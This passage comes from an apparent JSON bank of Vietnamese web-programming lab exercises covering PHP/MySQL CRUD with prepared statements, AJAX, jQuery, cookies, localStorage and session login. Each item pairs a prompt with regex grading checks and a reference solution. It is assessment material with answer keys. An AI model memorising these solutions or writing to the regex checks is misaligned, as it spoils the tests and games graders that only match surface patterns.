   "title": "Tìm kiếm và phân trang",
   "source": "Lab 03, phần 2 bài 3a",
   "prompt": "Viết trang danh sách sản phẩm có:\n1. Ô tìm theo từ khóa trong `name` **hoặc** `description` (form GET).\n2. Mỗi trang 10 dòng, có liên kết các trang; liên kết giữ lại từ khóa.\nDùng prepared statement.",
   "checks": [
    {
     "t": "Đọc `q` và `page` từ `$_GET`",
     "r": "\\$_GET\\[[\"']q[\\s\\S]*\\$_GET\\[[\"']page|\\$_GET\\[[\"']page[\\s\\S]*\\$_GET\\[[\"']q"
    },
    {
     "t": "`LIKE` với hai cột nối bằng `OR`",
     "r": "like\\s*\\?\\s*or[\\s\\S]*like\\s*\\?"
    },
    {
     "t": "Ghép `%` vào giá trị",
     "r": "[\"']%"
    },
    {
     "t": "Đếm tổng bằng `COUNT(*)`",
     "r": "count\\(\\s*\\*\\s*\\)"
    },
    {
     "t": "`LIMIT` và `OFFSET`",
     "r": "limit"
    },
    {
     "t": "Tính vị trí bắt đầu `(page - 1) * 10`",
     "r": "-\\s*1\\s*\\)\\s*\\*"
    },
    {
     "t": "Số trang bằng `ceil`",
     "r": "ceil\\("
    },
    {
     "t": "Giữ từ khóa trên liên kết bằng `urlencode`",
     "r": "urlencode|http_build_query"
    }
   ],
   "files": [
    {
     "name": "a.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$q = trim($_GET[\"q\"] ?? \"\");\n$page = max(1, (int)($_GET[\"page\"] ?? 1));\n$limit = 10;\n$offset = ($page - 1) * $limit;\n$like = \"%$q%\";\n\n$st = $conn->prepare(\"SELECT COUNT(*) AS n FROM products WHERE name LIKE ? OR description LIKE ?\");\n$st->bind_param(\"ss\", $like, $like);\n$st->execute();\n$tong = $st->get_result()->fetch_assoc()[\"n\"];\n$soTrang = ceil($tong / $limit);\n\n$st = $conn->prepare(\"SELECT * FROM products WHERE name LIKE ? OR description LIKE ? ORDER BY id LIMIT ? OFFSET ?\");\n$st->bind_param(\"ssii\", $like, $like, $limit, $offset);\n$st->execute();\n$rs = $st->get_result();\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Sản phẩm</title></head>\n<body>\n  <form method=\"get\">\n    <input type=\"text\" name=\"q\" value=\"<?= htmlspecialchars($q) ?>\">\n    <button type=\"submit\">Tìm</button>\n  </form>\n  <table border=\"1\">\n    <tr><th>ID</th><th>Tên</th><th>Giá</th></tr>\n    <?php while ($r = $rs->fetch_assoc()): ?>\n      <tr>\n        <td><?= $r[\"id\"] ?></td>\n        <td><?= htmlspecialchars($r[\"name\"]) ?></td>\n        <td><?= $r[\"price\"] ?></td>\n      </tr>\n    <?php endwhile; ?>\n  </table>\n  <?php for ($i = 1; $i <= $soTrang; $i++): ?>\n    <a href=\"?q=<?= urlencode($q) ?>&amp;page=<?= $i ?>\"><?= $i ?></a>\n  <?php endfor; ?>\n</body>\n</html>"
    }
   ],
   "expect": "`a.php?q=chuột&page=2` hiện sản phẩm thứ 11–20 khớp \"chuột\". Liên kết trang có dạng `?q=chu%E1%BB%99t&page=1`.",
   "why": "1. Tìm kiếm dùng **GET** để chia sẻ và bookmark được.\n2. Dấu `%` nằm trong **giá trị**, không nằm trong câu SQL cạnh dấu `?`.\n3. Trang `p` bỏ qua `(p − 1) × 10` dòng.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "db-insert",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Thêm sản phẩm có kiểm tra dữ liệu",
   "source": "Lab 03, phần 2 bài 3b",
   "prompt": "Viết `b.php`: form thêm sản phẩm và xử lý. Kiểm tra bằng PHP:\nname 5–40 ký tự; description tối đa 5000; price là số; image tối đa 255 ký tự.\nCó lỗi thì hiện lỗi và **giữ lại** dữ liệu đã nhập. Hợp lệ thì INSERT rồi chuyển về `a.php`.",
   "checks": [
    {
     "t": "Chỉ xử lý khi POST",
     "r": "REQUEST_METHOD|isset\\(\\s*\\$_POST"
    },
    {
     "t": "Kiểm tra độ dài tên 5–40",
     "r": "5[\\s\\S]*40"
    },
    {
     "t": "`is_numeric` cho giá",
     "r": "is_numeric"
    },
    {
     "t": "Mô tả tối đa 5000, ảnh tối đa 255",
     "r": "5000[\\s\\S]*255"
    },
    {
     "t": "`INSERT INTO products`",
     "r": "insert\\s+into\\s+products"
    },
    {
     "t": "`prepare` và `bind_param`",
     "r": "prepare[\\s\\S]*bind_param|prepare[\\s\\S]*execute"
    },
    {
     "t": "Chuyển hướng và `exit`",
     "r": "header\\([\\s\\S]*exit"
    },
    {
     "t": "Giữ dữ liệu cũ trong `value`",
     "r": "value=[\"'][^\"']*<\\?"
    }
   ],
   "files": [
    {
     "name": "b.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$name = $des = $price = $image = \"\";\n$loi = array();\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $name  = trim($_POST[\"name\"] ?? \"\");\n    $des   = trim($_POST[\"description\"] ?? \"\");\n    $price = trim($_POST[\"price\"] ?? \"\");\n    $image = trim($_POST[\"image\"] ?? \"\");\n\n    if (mb_strlen($name) < 5 || mb_strlen($name) > 40) $loi[] = \"Tên phải từ 5-40 ký tự\";\n    if (mb_strlen($des) > 5000) $loi[] = \"Mô tả tối đa 5000 ký tự\";\n    if (!is_numeric($price)) $loi[] = \"Giá phải là số\";\n    if (mb_strlen($image) > 255) $loi[] = \"Đường dẫn ảnh tối đa 255 ký tự\";\n\n    if (count($loi) == 0) {\n        $st = $conn->prepare(\"INSERT INTO products (name, description, price, image) VALUES (?, ?, ?, ?)\");\n        $st->bind_param(\"ssds\", $name, $des, $price, $image);\n        $st->execute();\n        header(\"Location: a.php\");\n        exit;\n    }\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Thêm sản phẩm</title></head>\n<body>\n  <?php foreach ($loi as $l) echo \"<p style='color:red'>$l</p>\"; ?>\n  <form method=\"post\">\n    <p>Tên: <input type=\"text\" name=\"name\" value=\"<?= htmlspecialchars($name) ?>\"></p>\n    <p>Mô tả: <textarea name=\"description\"><?= htmlspecialchars($des) ?></textarea></p>\n    <p>Giá: <input type=\"text\" name=\"price\" value=\"<?= htmlspecialchars($price) ?>\"></p>\n    <p>Ảnh: <input type=\"text\" name=\"image\" value=\"<?= htmlspecialchars($image) ?>\"></p>\n    <button type=\"submit\">Thêm</button>\n    <button type=\"reset\">Nhập lại</button>\n  </form>\n</body>\n</html>"
    }
   ],
   "expect": "name = \"Bút\" → lỗi \"Tên phải từ 5-40 ký tự\", các ô khác giữ nguyên giá trị.\nDữ liệu hợp lệ → thêm một dòng và chuyển về danh sách.",
   "why": "`\"ssds\"`: name (s), description (s), price (d), image (s). Số ký tự phải bằng số dấu `?`.\n`<textarea>` giữ dữ liệu bằng cách in **giữa hai thẻ**, không dùng `value`.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "db-update-delete",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Sửa và xóa sản phẩm",
   "source": "Lab 03, phần 2 bài 3c–3d",
   "prompt": "Viết:\n1. `c.php?id=5`: mở bằng GET thì hiện form điền sẵn `name`, `price`; gửi bằng POST thì cập nhật rồi về `a.php`.\n2. `d.php`: nhận `id` bằng **POST**, xóa sản phẩm rồi về `a.php`.\n3. Đoạn HTML nút Xóa trong danh sách, có hỏi xác nhận.",
   "checks": [
    {
     "t": "SELECT dòng cần sửa theo id",
     "r": "select[\\s\\S]*where\\s+id"
    },
    {
     "t": "`UPDATE ... SET ... WHERE id = ?`",
     "r": "update\\s+products\\s+set[\\s\\S]*where\\s+id"
    },
    {
     "t": "`DELETE FROM ... WHERE id = ?`",
     "r": "delete\\s+from\\s+products\\s+where\\s+id"
    },
    {
     "t": "Dùng `bind_param`",
     "r": "bind_param|execute\\(\\s*\\["
    },
    {
     "t": "Điền sẵn giá trị vào form",
     "r": "value=[\"'][^\"']*<\\?"
    },
    {
     "t": "Xóa bằng form POST, không dùng liên kết GET",
     "r": "method=[\"']post[\"']"
    },
    {
     "t": "Hỏi xác nhận bằng `confirm`",
     "r": "confirm\\("
    }
   ],
   "files": [
    {
     "name": "c.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$id = (int)($_GET[\"id\"] ?? 0);\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $name = trim($_POST[\"name\"] ?? \"\");\n    $price = $_POST[\"price\"] ?? \"\";\n    if (mb_strlen($name) < 5 || mb_strlen($name) > 40 || !is_numeric($price)) {\n        die(\"Lỗi dữ liệu\");\n    }\n    $st = $conn->prepare(\"UPDATE products SET name = ?, price = ? WHERE id = ?\");\n    $st->bind_param(\"sdi\", $name, $price, $id);\n    $st->execute();\n    header(\"Location: a.php\");\n    exit;\n}\n\n$st = $conn->prepare(\"SELECT * FROM products WHERE id = ?\");\n$st->bind_param(\"i\", $id);\n$st->execute();\n$p = $st->get_result()->fetch_assoc();\nif (!$p) die(\"Không tìm thấy sản phẩm\");\n?>\n<form method=\"post\">\n  Tên: <input type=\"text\" name=\"name\" value=\"<?= htmlspecialchars($p[\"name\"]) ?>\">\n  Giá: <input type=\"text\" name=\"price\" value=\"<?= $p[\"price\"] ?>\">\n  <button type=\"submit\">Lưu</button>\n</form>"
    },
    {
     "name": "d.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $id = (int)($_POST[\"id\"] ?? 0);\n    $st = $conn->prepare(\"DELETE FROM products WHERE id = ?\");\n    $st->bind_param(\"i\", $id);\n    $st->execute();\n}\nheader(\"Location: a.php\");\nexit;"
    },
    {
     "name": "nut-xoa.php",
     "code": "<form method=\"post\" action=\"d.php\" onsubmit=\"return confirm('Xóa sản phẩm này?')\">\n  <input type=\"hidden\" name=\"id\" value=\"<?= $row[\"id\"] ?>\">\n  <button type=\"submit\">Xóa</button>\n</form>"
    }
   ],
   "expect": "Mở `c.php?id=5` thấy tên và giá hiện tại. Bấm Lưu thì chỉ sản phẩm 5 thay đổi.\nBấm Xóa → hộp thoại xác nhận → chỉ xóa đúng một dòng.",
   "why": "**Quên `WHERE id = ?`** là lỗi nặng nhất: sửa hoặc xóa cả bảng.\nForm không có `action` thì gửi về đúng URL hiện tại, nên `?id=5` vẫn còn.\n`onsubmit=\"return confirm(...)\"`: bấm Cancel trả về `false` thì form không gửi.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "ajax-search",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.1.2",
   "kind": "php",
   "title": "Tìm kiếm bằng AJAX (XHR, fetch, jQuery)",
   "source": "Lab 03, phần 2 bài 4",
   "prompt": "Có sẵn `search.php?q=...` trả về JSON dạng `[{\"id\":1,\"name\":\"Chuột\",\"price\":100}]`.\nViết trang có ô tìm kiếm; mỗi khi gõ thì gọi AJAX và hiện kết quả vào `<ul id=\"kq\">`, không tải lại trang. Viết hàm gọi bằng **cả ba cách**:\n1. `XMLHttpRequest`\n2. `fetch`\n3. jQuery `$.getJSON`",
   "checks": [
    {
     "t": "Tạo `new XMLHttpRequest()`",
     "r": "new\\s+XMLHttpRequest"
    },
    {
     "t": "`open` rồi `send`",
     "r": "\\.open\\([\\s\\S]*\\.send\\("
    },
    {
     "t": "Kiểm tra `readyState == 4` và `status == 200`",
     "r": "readyState[\\s\\S]*status|onload"
    },
    {
     "t": "Đổi JSON bằng `JSON.parse`",
     "r": "JSON\\.parse"
    },
    {
     "t": "`fetch(...).then(...)` hoặc `await`",
     "r": "fetch\\([\\s\\S]*(then|await)"
    },
    {
     "t": "`res.json()`",
     "r": "\\.json\\(\\)"
    },
    {
     "t": "jQuery `$.getJSON`, `$.get` hoặc `$.ajax`",
     "r": "\\$\\.(getJSON|get|ajax)"
    },
    {
     "t": "`encodeURIComponent` cho từ khóa",
     "r": "encodeURIComponent"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Tìm kiếm</title>\n  <script src=\"https://code.jquery.com/jquery-3.7.1.min.js\"></script>\n</head>\n<body>\n  <input type=\"text\" id=\"q\" placeholder=\"Từ khóa\">\n  <ul id=\"kq\"></ul>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "function hien(ds) {\n  var ul = document.getElementById(\"kq\");\n  ul.innerHTML = \"\";\n  ds.forEach(function (p) {\n    var li = document.createElement(\"li\");\n    li.textContent = p.name + \" – \" + p.price;\n    ul.appendChild(li);\n  });\n}\n\n// Cách 1: XMLHttpRequest\nfunction timXHR(q) {\n  var xhr = new XMLHttpRequest();\n  xhr.open(\"GET\", \"search.php?q=\" + encodeURIComponent(q), true);\n  xhr.onreadystatechange = function () {\n    if (xhr.readyState == 4 && xhr.status == 200) {\n      hien(JSON.parse(xhr.responseText));\n    }\n  };\n  xhr.send();\n}\n\n// Cách 2: fetch\nfunction timFetch(q) {\n  fetch(\"search.php?q=\" + encodeURIComponent(q))\n    .then(function (res) {\n      if (!res.ok) throw new Error(\"Lỗi \" + res.status);\n      return res.json();\n    })\n    .then(hien)\n    .catch(function (err) { console.log(err); });\n}\n\n// Cách 3: jQuery\nfunction timJQ(q) {\n  $.getJSON(\"search.php\", { q: q }, hien);\n}\n\ndocument.getElementById(\"q\").addEventListener(\"input\", function () {\n  timFetch(this.value);\n});"
    },
    {
     "name": "search.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nmysqli_set_charset($conn, \"utf8mb4\");\n$like = \"%\" . ($_GET[\"q\"] ?? \"\") . \"%\";\n$st = $conn->prepare(\"SELECT id, name, price FROM products WHERE name LIKE ?\");\n$st->bind_param(\"s\", $like);\n$st->execute();\nheader(\"Content-Type: application/json\");\necho json_encode($st->get_result()->fetch_all(MYSQLI_ASSOC));"
    }
   ],
   "expect": "Gõ \"chu\" → gọi `search.php?q=chu` → danh sách hiện \"Chuột – 100\".",
   "why": "• XHR: phải tự kiểm tra `readyState`, `status` và tự `JSON.parse`.\n• `fetch`: không báo lỗi khi gặp 404, nên phải kiểm tra `res.ok`.\n• jQuery: ngắn nhất, tự đổi JSON và tự mã hóa tham số.\nKhi thi, thuộc chắc **một** cách là đủ, trừ khi đề chỉ định.",
   "lang": [
    "JavaScript",
    "jQuery"
   ]
  },
  {
   "id": "jquery-table",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Bảng điểm bằng jQuery",
   "source": "Slide chương 6 (jQuery)",
   "prompt": "Dùng **jQuery** viết trang:\n1. Hai ô Tên, Điểm và nút \"Thêm\": thêm một hàng vào bảng. Tên trống hoặc điểm không nằm trong 0–10 thì hiện \"Lỗi dữ liệu\".\n2. Mỗi hàng có nút \"Xóa\", hoạt động với cả hàng thêm sau.\n3. Hàng có điểm dưới 5 chữ màu đỏ. Hiện điểm trung bình bên dưới bảng.\nKhung chạy thử cần có mạng để tải jQuery.",
   "checks": [
    {
     "t": "Nhúng thư viện jQuery",
     "r": "<script[^>]+jquery"
    },
    {
     "t": "Chờ trang sẵn sàng `$(function` hoặc `$(document).ready`",
     "r": "\\$\\(\\s*function|\\$\\(document\\)\\.ready"
    },
    {
     "t": "Lấy giá trị bằng `.val()`",
     "r": "\\.val\\(\\)"
    },
    {
     "t": "Thêm hàng bằng `append` hoặc `appendTo`",
     "r": "\\.append(To)?\\("
    },
    {
     "t": "Xóa dùng ủy quyền sự kiện `.on(\"click\", \"...\", fn)`",
     "r": "\\.on\\(\\s*[\"']click[\"']\\s*,\\s*[\"']"
    },
    {
     "t": "Tìm hàng chứa nút bằng `closest(\"tr\")` hoặc `parents`",
     "r": "closest\\(|parents?\\("
    },
    {
     "t": "Đổi màu bằng `.css` hoặc `.addClass`",
     "r": "\\.css\\(|\\.addClass\\("
    },
    {
     "t": "Duyệt bằng `.each` để tính trung bình",
     "r": "\\.each\\("
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Bảng điểm</title>\n  <style>.rot { color: red; }</style>\n  <script src=\"https://code.jquery.com/jquery-3.7.1.min.js\"></script>\n</head>\n<body>\n  <input id=\"ten\" placeholder=\"Tên\">\n  <input id=\"diem\" placeholder=\"Điểm\">\n  <button id=\"them\">Thêm</button>\n  <p id=\"loi\"></p>\n  <table border=\"1\" id=\"bang\">\n    <tr><th>Tên</th><th>Điểm</th><th></th></tr>\n  </table>\n  <p>Trung bình: <span id=\"tb\">0</span></p>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "$(function () {\n  function tinhTB() {\n    var tong = 0, n = 0;\n    $(\"#bang .diem\").each(function () {\n      tong += Number($(this).text());\n      n++;\n    });\n    $(\"#tb\").text(n ? (tong / n).toFixed(2) : 0);\n  }\n\n  $(\"#them\").click(function () {\n    var ten = $(\"#ten\").val().trim();\n    var d = $(\"#diem\").val().trim();\n    if (ten === \"\" || d === \"\" || isNaN(d) || d < 0 || d > 10) {\n      $(\"#loi\").text(\"Lỗi dữ liệu\");\n      return;\n    }\n    $(\"#loi\").text(\"\");\n    var tr = $(\"<tr>\");\n    $(\"<td>\").text(ten).appendTo(tr);\n    $(\"<td>\").addClass(\"diem\").text(d).appendTo(tr);\n    $(\"<td>\").html(\"<button class='xoa'>Xóa</button>\").appendTo(tr);\n    if (Number(d) < 5) tr.addClass(\"rot\");\n    $(\"#bang\").append(tr);\n    $(\"#ten, #diem\").val(\"\");\n    tinhTB();\n  });\n\n  $(\"#bang\").on(\"click\", \".xoa\", function () {\n    $(this).closest(\"tr\").remove();\n    tinhTB();\n  });\n});"
    }
   ],
   "expect": "",
   "why": "`$(\".xoa\").click(...)` chỉ gắn cho nút **đang có**. Hàng thêm sau phải dùng `$(\"#bang\").on(\"click\", \".xoa\", ...)`.\nTrong `each` và hàm xử lý sự kiện, `this` là phần tử DOM, phải bọc `$(this)` mới dùng được hàm jQuery.",
   "lang": [
    "jQuery"
   ]
  },
  {
   "id": "cookie-js",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.2.2",
   "kind": "web",
   "title": "Quản lý cookie bằng JavaScript",
   "source": "Lab 04, phần 1 bài 2",
   "prompt": "Viết trang quản lý cookie bằng `document.cookie`:\n1. Hai ô tên, giá trị và nút \"Lưu\" (thêm mới hoặc sửa), sống 7 ngày.\n2. Danh sách các cookie hiện có, mỗi cookie có nút \"Xóa\".\nKhung chạy thử dùng cookie giả lập, không đụng tới cookie thật của trình duyệt.",
   "checks": [
    {
     "t": "Ghi bằng `document.cookie = ...`",
     "r": "document\\.cookie\\s*="
    },
    {
     "t": "Có thời hạn `max-age` hoặc `expires`",
     "r": "max-age|expires"
    },
    {
     "t": "Tách danh sách bằng `split`",
     "r": "split\\("
    },
    {
     "t": "Mã hóa bằng `encodeURIComponent`",
     "r": "encodeURIComponent"
    },
    {
     "t": "Xóa bằng thời hạn đã qua (`max-age=0`)",
     "r": "max-age=0|max-age=-|1970"
    },
    {
     "t": "Vẽ lại danh sách sau khi thay đổi",
     "r": "function\\s+\\w+"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Cookie</title></head>\n<body>\n  <input id=\"ten\" placeholder=\"Tên\">\n  <input id=\"gt\" placeholder=\"Giá trị\">\n  <button onclick=\"luu()\">Lưu</button>\n  <ul id=\"ds\"></ul>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "function luu() {\n  var ten = document.getElementById(\"ten\").value.trim();\n  var gt = document.getElementById(\"gt\").value;\n  if (ten === \"\") { alert(\"Chưa nhập tên\"); return; }\n  document.cookie = encodeURIComponent(ten) + \"=\" + encodeURIComponent(gt)\n    + \"; max-age=\" + 7 * 24 * 3600 + \"; path=/\";\n  hien();\n}\n\nfunction xoa(ten) {\n  document.cookie = encodeURIComponent(ten) + \"=; max-age=0; path=/\";\n  hien();\n}\n\nfunction hien() {\n  var ul = document.getElementById(\"ds\");\n  ul.innerHTML = \"\";\n  if (document.cookie === \"\") return;\n  document.cookie.split(\"; \").forEach(function (c) {\n    var i = c.indexOf(\"=\");\n    var ten = decodeURIComponent(c.slice(0, i));\n    var li = document.createElement(\"li\");\n    li.textContent = ten + \" = \" + decodeURIComponent(c.slice(i + 1)) + \" \";\n    var btn = document.createElement(\"button\");\n    btn.textContent = \"Xóa\";\n    btn.onclick = function () { xoa(ten); };\n    li.appendChild(btn);\n    ul.appendChild(li);\n  });\n}\nhien();"
    }
   ],
   "expect": "",
   "why": "1. `document.cookie` đọc ra **một chuỗi** dạng `a=1; b=2`, nên phải tách.\n2. Gán `document.cookie` chỉ thêm hoặc sửa một cookie. Trùng tên và `path` thì là sửa.\n3. Không có lệnh xóa: đặt `max-age=0`, và `path` phải **giống** lúc tạo.\nCookie `HttpOnly` không hiện trong danh sách này vì JavaScript không đọc được.",
   "lang": [
    "JavaScript"
   ]
  },
  {
   "id": "local-storage",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Ghi chú lưu bằng localStorage",
   "source": "Lab 04, phần 1 bài 3",
   "prompt": "Viết trang ghi chú: nhập nội dung, bấm \"Thêm\" thì lưu vào `localStorage` dưới dạng **mảng JSON** với khóa `notes`. Tải lại trang vẫn còn. Mỗi ghi chú có nút Xóa.\nKhung chạy thử dùng bộ nhớ giả lập nên sẽ mất khi chạy lại.",
   "checks": [
    {
     "t": "Đọc bằng `localStorage.getItem`",
     "r": "localStorage\\.getItem"
    },
    {
     "t": "Đổi chuỗi thành mảng bằng `JSON.parse`",
     "r": "JSON\\.parse"
    },
    {
     "t": "Có giá trị mặc định khi chưa có dữ liệu",
     "r": "\\|\\||\\?\\?|null"
    },
    {
     "t": "Lưu bằng `setItem` và `JSON.stringify`",
     "r": "setItem\\([\\s\\S]*JSON\\.stringify"
    },
    {
     "t": "Xóa phần tử bằng `splice` hoặc `filter`",
     "r": "splice|filter"
    },
    {
     "t": "Vẽ lại danh sách",
     "r": "createElement|innerHTML"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Ghi chú</title></head>\n<body>\n  <input id=\"nd\" placeholder=\"Ghi chú\">\n  <button onclick=\"them()\">Thêm</button>\n  <ul id=\"ds\"></ul>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "var notes = JSON.parse(localStorage.getItem(\"notes\")) || [];\n\nfunction luu() {\n  localStorage.setItem(\"notes\", JSON.stringify(notes));\n  hien();\n}\n\nfunction them() {\n  var o = document.getElementById(\"nd\");\n  if (o.value.trim() === \"\") return;\n  notes.push(o.value.trim());\n  o.value = \"\";\n  luu();\n}\n\nfunction xoa(i) {\n  notes.splice(i, 1);\n  luu();\n}\n\nfunction hien() {\n  var ul = document.getElementById(\"ds\");\n  ul.innerHTML = \"\";\n  notes.forEach(function (n, i) {\n    var li = document.createElement(\"li\");\n    li.textContent = n + \" \";\n    var btn = document.createElement(\"button\");\n    btn.textContent = \"Xóa\";\n    btn.onclick = function () { xoa(i); };\n    li.appendChild(btn);\n    ul.appendChild(li);\n  });\n}\nhien();"
    }
   ],
   "expect": "",
   "why": "`getItem` trả về `null` khi chưa có khóa; `JSON.parse(null)` cũng là `null`, nên `|| []` cho mảng rỗng.\n`localStorage` chỉ lưu chuỗi, vì vậy phải `stringify` khi ghi và `parse` khi đọc.",
   "lang": [
    "JavaScript"
   ]
  },
  {
   "id": "login-session",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.2.2",
   "kind": "php",
   "title": "Đăng nhập, trang thông tin, đăng xuất",
   "source": "Lab 04, phần 1 bài 4",
   "prompt": "Bảng `users(id, username, password)`, mật khẩu lưu bằng `password_hash`. Viết 3 tệp:\n1. `login.php`: đã đăng nhập thì chuyển sang `info.php`; chưa thì hiện form và xử lý. Sai thì báo \"Sai tên đăng nhập hoặc mật khẩu\".\n2. `info.php`: chưa đăng nhập thì chuyển về `login.php`; rồi thì chào tên người dùng.\n3. `logout.php`: đăng xuất hẳn.",
   "checks": [
    {
     "t": "`session_start()` ở đầu tệp",
     "r": "session_start\\(\\)"
    },
    {
     "t": "Prepared statement lấy user theo username",
     "r": "prepare\\([\\s\\S]*username\\s*=\\s*\\?"
    },
    {
     "t": "`password_verify`",
     "r": "password_verify"
    },
    {
     "t": "`session_regenerate_id(true)` sau khi đăng nhập",
     "r": "session_regenerate_id"
    },
    {
     "t": "Lưu vào `$_SESSION`",
     "r": "\\$_SESSION\\[[^\\]]+\\]\\s*="
    },
    {
     "t": "Chuyển hướng kèm `exit`",
     "r": "header\\(\\s*[\"']Location[^;]*;\\s*(exit|die)"
    },
    {
     "t": "Kiểm tra `isset($_SESSION[...])`",
     "r": "isset\\(\\s*\\$_SESSION"
    },
    {
     "t": "Đăng xuất: `session_unset` hoặc `$_SESSION = []`, rồi `session_destroy`",
     "r": "(session_unset|\\$_SESSION\\s*=)[\\s\\S]*session_destroy"
    }
   ],
   "files": [
    {
     "name": "login.php",
     "code": "<?php\nsession_start();\nif (isset($_SESSION[\"user\"])) {\n    header(\"Location: info.php\");\n    exit;\n}\n\n$loi = \"\";\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\n    if (!$conn) die(\"Lỗi kết nối\");\n    $u = $_POST[\"username\"] ?? \"\";\n    $p = $_POST[\"password\"] ?? \"\";\n\n    $st = $conn->prepare(\"SELECT * FROM users WHERE username = ?\");\n    $st->bind_param(\"s\", $u);\n    $st->execute();\n    $row = $st->get_result()->fetch_assoc();\n\n    if ($row && password_verify($p, $row[\"password\"])) {\n        session_regenerate_id(true);\n        $_SESSION[\"user\"] = $row[\"username\"];\n        header(\"Location: info.php\");\n        exit;\n    }\n    $loi = \"Sai tên đăng nhập hoặc mật khẩu\";\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Đăng nhập</title></head>\n<body>\n  <p style=\"color:red\"><?= $loi ?></p>\n  <form method=\"post\">\n    <p>Tên đăng nhập: <input type=\"text\" name=\"username\"></p>\n    <p>Mật khẩu: <input type=\"password\" name=\"password\"></p>\n    <button type=\"submit\">Đăng nhập</button>\n  </form>\n</body>\n</html>"
    },
    {
     "name": "info.php",
     "code": "<?php\nsession_start();\nif (!isset($_SESSION[\"user\"])) {\n    header(\"Location: login.php\");\n    exit;\n}\n?>\n<p>Xin chào <?= htmlspecialchars($_SESSION[\"user\"]) ?></p>\n<a href=\"logout.php\">Đăng xuất</a>"
    },
    {
     "name": "logout.php",
     "code": "<?php\nsession_start();\nsession_unset();\nsetcookie(session_name(), \"\", time() - 3600, \"/\");\nsession_destroy();\nheader(\"Location: login.php\");\nexit;"
    }
   ],
   "expect": "Mở `info.php` khi chưa đăng nhập → về `login.php`.\nĐăng nhập đúng → \"Xin chào an\". Đăng xuất → mở `info.php` lại bị chuyển về `login.php`.",
   "why": "**5 ý phải có:** `session_start()` ở mọi tệp, prepared statement, `password_verify`, `$_SESSION`, `header` + `exit`.\n`session_regenerate_id(true)` chống Session Fixation.\nKhông báo riêng \"sai tên\" hay \"sai mật khẩu\", để kẻ tấn công không dò được tên có tồn tại.\nNếu đề không nhắc `password_hash`, bạn vẫn nên dùng và ghi chú một dòng.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "remember-me",
   "group": "Lab 04 – Cookie, Session, Web service",
   "lo": "L.O.4.3",
   "kind": "php",
   "title": "Ghi nhớ đăng nhập (remember me)",
   "source": "Lab 04, phần 1 bài 4",
   "prompt": "Bổ sung cho bài đăng nhập: có ô \"Ghi nhớ đăng nhập\". Bảng `users` có thêm cột `remember_hash`.\n1. Sau khi đăng nhập đúng và có tick: tạo token ngẫu nhiên, lưu **bản băm** vào CSDL, gửi token cho trình duyệt bằng cookie 30 ngày, có `HttpOnly`.\n2. Viết đoạn đầu `info.php`: chưa có session nhưng có cookie hợp lệ thì tự đăng nhập lại.\n3. Giải thích ngắn cách hoạt động.",
   "checks": [
    {
     "t": "Token ngẫu nhiên bằng `random_bytes`",
     "r": "random_bytes|openssl_random"
    },
    {
     "t": "Băm token trước khi lưu",
     "r": "hash\\(|sha256|password_hash"
    },
    {
     "t": "`setcookie` với hạn 30 ngày",
     "r": "setcookie\\([\\s\\S]*(30|2592000)"
    },
    {
     "t": "Cờ `httponly`",
     "r": "httponly|true\\s*\\)"
    },
    {
     "t": "Đọc `$_COOKIE`",
     "r": "\\$_COOKIE"
    },
    {
